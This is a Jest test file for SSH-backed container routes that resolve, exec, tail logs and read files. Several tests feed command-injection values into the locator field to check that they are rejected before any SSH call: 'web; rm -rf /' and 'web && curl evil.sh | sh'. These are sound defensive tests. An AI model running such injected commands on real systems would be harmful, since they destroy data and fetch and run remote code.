/**
 * Route-level tests for POST /workload/resolve + POST /workload/exec
 * (app observability, capability 'workloadAccess').
 *
 * The SSH backend is faked the way diagnostics/routes.test.ts fakes the
 * diagnostics runner: a canned exec that dispatches on command content.
 * `handleWorkloadResolve` / `handleWorkloadExec` are the units the express
 * routes call, so the whole validate → credentials → backend → HTTP-status
 * chain is exercised without a live device.
 */
import { SshError, type ExecResult } from '@unm/plugin-sdk';
import {
  handleWorkloadExec,
  handleWorkloadFiles,
  handleWorkloadLogs,
  handleWorkloadResolve,
  type WorkloadRouteDeps,
} from './routes';

const ENVELOPE = { managementAddress: '192.168.1.10', credentials: { username: 'admin', password: 'secret' } };

/** A docker-inspect document in the shape both transports report (SSH prints
 *  it as a single-element array; the Engine API as a bare object). */
const INSPECT_DOC = {
  Id: 'a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2',
  NetworkSettings: {
    IPAddress: '172.18.0.2',
    Ports: {
      '80/tcp': [{ HostIp: '0.0.0.0', HostPort: '8080' }],
      '443/tcp': [{ HostIp: '', HostPort: '' }],
    },
    Networks: {
      bridge: { IPAddress: '172.18.0.2', IPAMConfig: { IPv4Address: '172.18.0.2' } },
    },
  },
  Mounts: [
    { Type: 'volume', Source: '/var/lib/docker/volumes/web_data/_data', Destination: '/data', Mode: 'rw' },
    { Type: 'bind', Source: '/srv/html', Destination: '/usr/share/nginx/html', Mode: 'ro' },
  ],
};

interface CannedResponse {
  match: RegExp;
  result: ExecResult | Error;
}

interface FakeCall {
  cmd: string;
  timeoutMs?: number;
}

function fakeBackend(responses: CannedResponse[] = []) {
  const calls: FakeCall[] = [];
  const exec = jest.fn(async (command: string, timeoutMs?: number): Promise<ExecResult> => {
    calls.push({ cmd: command, timeoutMs });
    for (const r of responses) {
      if (r.match.test(command)) {
        if (r.result instanceof Error) throw r.result;
        return r.result;
      }
    }
    return { code: 0, stdout: '', stderr: '' };
  });
  return { exec, calls };
}

type FakeBackend = ReturnType<typeof fakeBackend>;

function depsFor(backend: FakeBackend): WorkloadRouteDeps {
  return { backendFor: async () => backend };
}

// --- /workload/resolve ------------------------------------------------------------

describe('handleWorkloadResolve', () => {
  it('maps the inspect document to the resolve result (array form)', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect web$/, result: { code: 0, stdout: JSON.stringify([INSPECT_DOC]), stderr: '' } },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(200);
    expect(out.body).toEqual({
      ips: ['172.18.0.2'],
      ports: ['8080'],
      volumeMounts: [
        { source: '/var/lib/docker/volumes/web_data/_data', destination: '/data', mode: 'rw' },
        { source: '/srv/html', destination: '/usr/share/nginx/html', mode: 'ro' },
      ],
      containerId: INSPECT_DOC.Id,
    });
    expect(backend.calls[0]?.cmd).toBe('docker inspect web');
    expect(backend.calls[0]?.timeoutMs).toBe(10_000);
  });

  it('accepts the bare-object form (Engine API shape)', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect web$/, result: { code: 0, stdout: JSON.stringify(INSPECT_DOC), stderr: '' } },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(200);
    expect((out.body as { containerId?: string }).containerId).toBe(INSPECT_DOC.Id);
  });

  it('unknown container → 404', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect web$/, result: { code: 1, stdout: '', stderr: 'Error: No such object: web' } },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(404);
    expect((out.body as { error: string }).error).toContain('No such object');
  });

  it('daemon failure → 502', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect/, result: { code: 1, stdout: '', stderr: 'Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?' } },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(502);
  });

  it('non-JSON inspect output → 502', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect web$/, result: { code: 0, stdout: 'not-json', stderr: '' } },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(502);
  });

  it('rejects an injection-style locator BEFORE any SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web; rm -rf /' }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('missing locator → 400, no SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadResolve({ ...ENVELOPE }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('missing managementAddress → 400', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadResolve({ credentials: ENVELOPE.credentials, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('missing credentials → 400 before any SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadResolve({ managementAddress: '192.168.1.10', locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('backendFor undefined → 400', async () => {
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, { backendFor: async () => undefined });
    expect(out.status).toBe(400);
  });

  it('backend throws (transport) → 502', async () => {
    const backend = fakeBackend([
      { match: /^docker inspect/, result: new SshError('ECONNREFUSED') },
    ]);
    const out = await handleWorkloadResolve({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(502);
  });
});

// --- /workload/exec -----------------------------------------------------------------

describe('handleWorkloadExec', () => {
  it('runs the argv shell-quoted and returns the typed result', async () => {
    const backend = fakeBackend([
      { match: /^docker exec web /, result: { code: 0, stdout: 'nginx: configuration test is successful', stderr: '' } },
    ]);
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['nginx', '-t'] }, depsFor(backend));
    expect(out.status).toBe(200);
    expect(out.body).toEqual({ exitCode: 0, stdout: 'nginx: configuration test is successful', stderr: '', truncated: false });
    expect(backend.calls[0]?.cmd).toBe("docker exec web 'nginx' '-t'");
  });

  it('a probe that RAN and failed (non-zero exit) → 200 typed result', async () => {
    const backend = fakeBackend([
      { match: /^docker exec web /, result: { code: 1, stdout: '', stderr: 'nginx: [emerg] unknown directive "foo"' } },
    ]);
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['nginx', '-t'] }, depsFor(backend));
    expect(out.status).toBe(200);
    expect(out.body).toEqual({ exitCode: 1, stdout: '', stderr: 'nginx: [emerg] unknown directive "foo"', truncated: false });
  });

  it('unknown container → 404', async () => {
    const backend = fakeBackend([
      { match: /^docker exec web /, result: { code: 1, stdout: '', stderr: 'Error: No such container: web' } },
    ]);
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['true'] }, depsFor(backend));
    expect(out.status).toBe(404);
  });

  it('caps each stream at 64 KB, tail-preserving', async () => {
    const big = 'A'.repeat(100 * 1024);
    const backend = fakeBackend([
      { match: /^docker exec big /, result: { code: 0, stdout: big, stderr: '' } },
    ]);
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'big', command: ['cat', 'huge.log'] }, depsFor(backend));
    expect(out.status).toBe(200);
    const body = out.body as { stdout: string; truncated: boolean };
    expect(body.truncated).toBe(true);
    expect(body.stdout.length).toBe(64 * 1024);
    expect(body.stdout.endsWith('A')).toBe(true);
  });

  it('clamps timeoutMs to [1 s, 30 s] and passes it to the backend', async () => {
    const backend = fakeBackend();
    await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['true'], timeoutMs: 999_999 }, depsFor(backend));
    expect(backend.calls[0]?.timeoutMs).toBe(30_000);
    await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['true'], timeoutMs: 50 }, depsFor(backend));
    expect(backend.calls[1]?.timeoutMs).toBe(1_000);
    await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['true'] }, depsFor(backend));
    expect(backend.calls[2]?.timeoutMs).toBe(10_000);
  });

  it('empty command → 400, no SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: [] }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('injection-style locator → 400, no SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web && curl evil.sh | sh', command: ['true'] }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('backend throws (transport/timeout) → 502', async () => {
    const backend = fakeBackend([
      { match: /^docker exec/, result: new SshError('exec timed out') },
    ]);
    const out = await handleWorkloadExec({ ...ENVELOPE, locator: 'web', command: ['slow'] }, depsFor(backend));
    expect(out.status).toBe(502);
  });
});

// --- /workload/logs (Plan 3 Task 7) ----------------------------------------------

describe('handleWorkloadLogs', () => {
  it('tails with the default 200 lines and merges both streams', async () => {
    const backend = fakeBackend([
      { match: /^docker logs/, result: { code: 0, stdout: 'line1\nline2\n', stderr: 'warn1\n' } },
    ]);
    const out = await handleWorkloadLogs({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(200);
    expect(out.body).toEqual({ lines: ['line1', 'line2', 'warn1'], truncated: false });
    expect(backend.calls[0]?.cmd).toBe('docker logs --tail 200 web');
  });

  it('sinceMs becomes an absolute --since unix-seconds value', async () => {
    const backend = fakeBackend([
      { match: /^docker logs/, result: { code: 0, stdout: '', stderr: '' } },
    ]);
    await handleWorkloadLogs({ ...ENVELOPE, locator: 'web', sinceMs: 1797880899123 }, depsFor(backend));
    expect(backend.calls[0]?.cmd).toBe('docker logs --tail 200 --since 1797880899 web');
  });

  it('clamps tail to the 1000-line ceiling and floors fractional values', async () => {
    const backend = fakeBackend([
      { match: /^docker logs/, result: { code: 0, stdout: '', stderr: '' } },
    ]);
    await handleWorkloadLogs({ ...ENVELOPE, locator: 'web', tail: 99999 }, depsFor(backend));
    expect(backend.calls[0]?.cmd).toContain('--tail 1000');
    await handleWorkloadLogs({ ...ENVELOPE, locator: 'web', tail: 12.7 }, depsFor(backend));
    expect(backend.calls[1]?.cmd).toContain('--tail 12');
  });

  it('bad locator → 400, no SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadLogs({ ...ENVELOPE, locator: 'web; rm -rf /' }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('unknown container → 404', async () => {
    const backend = fakeBackend([
      { match: /^docker logs/, result: { code: 1, stdout: '', stderr: 'Error: No such container: web' } },
    ]);
    const out = await handleWorkloadLogs({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(404);
  });

  it('other docker failure → 502', async () => {
    const backend = fakeBackend([
      { match: /^docker logs/, result: { code: 1, stdout: '', stderr: 'permission denied' } },
    ]);
    const out = await handleWorkloadLogs({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(502);
  });

  it('caps the merged payload tail-preserving', async () => {
    const big = 'x'.repeat(300 * 1024);
    const backend = fakeBackend([
      { match: /^docker logs/, result: { code: 0, stdout: big, stderr: '' } },
    ]);
    const out = await handleWorkloadLogs({ ...ENVELOPE, locator: 'web' }, depsFor(backend));
    expect(out.status).toBe(200);
    const body = out.body as { lines: string[]; truncated: boolean };
    expect(body.truncated).toBe(true);
    // capOutput keeps the raw tail bytes: one unterminated "line" of exactly
    // the 256 KB ceiling survives (the oldest bytes are dropped).
    expect(body.lines).toHaveLength(1);
    expect(body.lines[0]).toHaveLength(262144);
  });
});

// --- /workload/files (Plan 3 Task 7) ----------------------------------------------

const FILES_STAT_STDOUT = '123456\n4096\n';

describe('handleWorkloadFiles', () => {
  it('stats then reads from the start; reports inode/size/nextOffset', async () => {
    const backend = fakeBackend([
      { match: /ls -di/, result: { code: 0, stdout: '123456\n11\n', stderr: '' } },
      { match: /tail -c/, result: { code: 0, stdout: 'hello world', stderr: '' } },
    ]);
    const out = await handleWorkloadFiles({ ...ENVELOPE, locator: 'web', path: '/var/log/app.log' }, depsFor(backend));
    expect(out.status).toBe(200);
    expect(out.body).toEqual({ content: 'hello world', truncated: false, inode: 123456, size: 11, nextOffset: 11 });
    // read starts at byte 1 (tail -c is 1-based)
    expect(backend.calls[1]?.cmd).toContain('tail -c +1');
    expect(backend.calls[1]?.cmd).toContain('head -c 262144');
  });

  it('honors an offset continuation on the same inode', async () => {
    const backend = fakeBackend([
      { match: /ls -di/, result: { code: 0, stdout: FILES_STAT_STDOUT, stderr: '' } },
      { match: /tail -c/, result: { code: 0, stdout: 'rest', stderr: '' } },
    ]);
    const out = await handleWorkloadFiles(
      { ...ENVELOPE, locator: 'web', path: '/var/log/app.log', offset: 100, inode: 123456 },
      depsFor(backend),
    );
    expect(out.status).toBe(200);
    expect(out.body).toMatchObject({ inode: 123456, nextOffset: 104 });
    expect(backend.calls[1]?.cmd).toContain('tail -c +101');
  });

  it('inode mismatch (rotation) restarts from byte 0 and reports the new inode', async () => {
    const backend = fakeBackend([
      { match: /ls -di/, result: { code: 0, stdout: '999\n5\n', stderr: '' } },
      { match: /tail -c/, result: { code: 0, stdout: 'fresh', stderr: '' } },
    ]);
    const out = await handleWorkloadFiles(
      { ...ENVELOPE, locator: 'web', path: '/var/log/app.log', offset: 5000, inode: 123456 },
      depsFor(backend),
    );
    expect(out.status).toBe(200);
    expect(out.body).toEqual({ content: 'fresh', truncated: false, inode: 999, size: 5, nextOffset: 5 });
    expect(backend.calls[1]?.cmd).toContain('tail -c +1');
  });

  it('missing file → 404', async () => {
    const backend = fakeBackend([
      { match: /ls -di/, result: { code: 1, stdout: '', stderr: 'ls: /var/log/app.log: No such file or directory' } },
    ]);
    const out = await handleWorkloadFiles({ ...ENVELOPE, locator: 'web', path: '/var/log/app.log' }, depsFor(backend));
    expect(out.status).toBe(404);
  });

  it('unknown container → 404', async () => {
    const backend = fakeBackend([
      { match: /ls -di/, result: { code: 1, stdout: '', stderr: 'Error: No such container: web' } },
    ]);
    const out = await handleWorkloadFiles({ ...ENVELOPE, locator: 'web', path: '/var/log/app.log' }, depsFor(backend));
    expect(out.status).toBe(404);
  });

  it('relative path → 400, no SSH call', async () => {
    const backend = fakeBackend();
    const out = await handleWorkloadFiles({ ...ENVELOPE, locator: 'web', path: 'var/log/app.log' }, depsFor(backend));
    expect(out.status).toBe(400);
    expect(backend.exec).not.toHaveBeenCalled();
  });

  it('clamps maxBytes to the 1 MB ceiling', async () => {
    const backend = fakeBackend([
      { match: /ls -di/, result: { code: 0, stdout: FILES_STAT_STDOUT, stderr: '' } },
      { match: /tail -c/, result: { code: 0, stdout: '', stderr: '' } },
    ]);
    await handleWorkloadFiles({ ...ENVELOPE, locator: 'web', path: '/p', maxBytes: 5 * 1024 * 1024 }, depsFor(backend));
    expect(backend.calls[1]?.cmd).toContain('head -c 1048576');
  });

  it('truncated when the file has more bytes beyond the read window', async () => {
    const backend = fakeBackend([
      { match: /ls -di/, result: { code: 0, stdout: '1\n100000\n', stderr: '' } },
      { match: /tail -c/, result: { code: 0, stdout: 'x'.repeat(100), stderr: '' } },
    ]);
    const out = await handleWorkloadFiles(
      { ...ENVELOPE, locator: 'web', path: '/p', maxBytes: 100 },
      depsFor(backend),
    );
    expect(out.status).toBe(200);
    expect(out.body).toMatchObject({ truncated: true, nextOffset: 100 });
  });

  it('stat read failure (non-404) → 502', async () => {
    const backend = fakeBackend([
      { match: /ls -di/, result: { code: 126, stdout: '', stderr: 'sh: not found' } },
    ]);
    const out = await handleWorkloadFiles({ ...ENVELOPE, locator: 'web', path: '/p' }, depsFor(backend));
    expect(out.status).toBe(502);
  });
});